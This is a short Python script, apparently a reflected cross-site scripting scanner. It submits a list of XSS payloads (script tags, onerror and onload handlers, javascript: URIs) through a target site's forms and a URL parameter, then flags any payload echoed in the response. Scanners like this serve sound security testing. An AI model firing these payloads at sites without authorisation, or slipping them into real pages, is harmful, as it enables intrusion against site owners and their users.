#!/usr/bin/env python3
import requests
import urllib.parse
from bs4 import BeautifulSoup
import time

def scan(target_url):
    print(f"\n🔍 XSS Scanner - Testing: {target_url}")
    print("=" * 60)
    
    # XSS payloads
    payloads = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "javascript:alert('XSS')",
        "<svg onload=alert('XSS')>",
        "';alert('XSS');//",
        "<iframe src=javascript:alert('XSS')>",
        "<body onload=alert('XSS')>",
        "<input onfocus=alert('XSS') autofocus>",
        "<select onfocus=alert('XSS') autofocus>",
        "<textarea onfocus=alert('XSS') autofocus>"
    ]
    
    vulnerabilities_found = 0
    
    try:
        # Get the page first to find forms
        response = requests.get(target_url, timeout=10)
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        print(f"Found {len(forms)} forms to test")
        
        for form_idx, form in enumerate(forms, 1):
            print(f"\n🎯 Testing Form {form_idx}")
            action = form.get('action', '')
            method = form.get('method', 'get').lower()
            
            # Build form URL
            if action:
                form_url = urllib.parse.urljoin(target_url, action)
            else:
                form_url = target_url
            
            # Find input fields
            inputs = form.find_all(['input', 'textarea', 'select'])
            
            for payload in payloads:
                form_data = {}
                
                # Fill form with payload
                for input_field in inputs:
                    field_name = input_field.get('name', '')
                    field_type = input_field.get('type', 'text')
                    
                    if field_name and field_type not in ['submit', 'button', 'hidden']:
                        form_data[field_name] = payload
                
                if form_data:
                    try:
                        if method == 'post':
                            test_response = requests.post(form_url, data=form_data, timeout=10)
                        else:
                            test_response = requests.get(form_url, params=form_data, timeout=10)
                        
                        # Check if payload is reflected
                        if payload in test_response.text:
                            print(f"🚨 POTENTIAL XSS VULNERABILITY!")
                            print(f"   Payload: {payload}")
                            print(f"   Form URL: {form_url}")
                            print(f"   Method: {method.upper()}")
                            vulnerabilities_found += 1
                        
                        time.sleep(1)
                        
                    except requests.exceptions.RequestException as e:
                        print(f"❌ Error testing form: {e}")
        
        # Test URL parameters
        print(f"\n🎯 Testing URL Parameters")
        for payload in payloads[:5]:  # Test fewer payloads for URL params
            test_url = f"{target_url}?test={urllib.parse.quote(payload)}"
            try:
                response = requests.get(test_url, timeout=10)
                if payload in response.text:
                    print(f"🚨 POTENTIAL XSS IN URL PARAMETER!")
                    print(f"   Payload: {payload}")
                    print(f"   URL: {test_url}")
                    vulnerabilities_found += 1
                
                time.sleep(1)
                
            except requests.exceptions.RequestException as e:
                print(f"❌ Error testing URL parameter: {e}")
    
    except requests.exceptions.RequestException as e:
        print(f"❌ Error accessing target: {e}")
    
    print(f"\n📊 Scan Complete: {vulnerabilities_found} potential XSS vulnerabilities found")
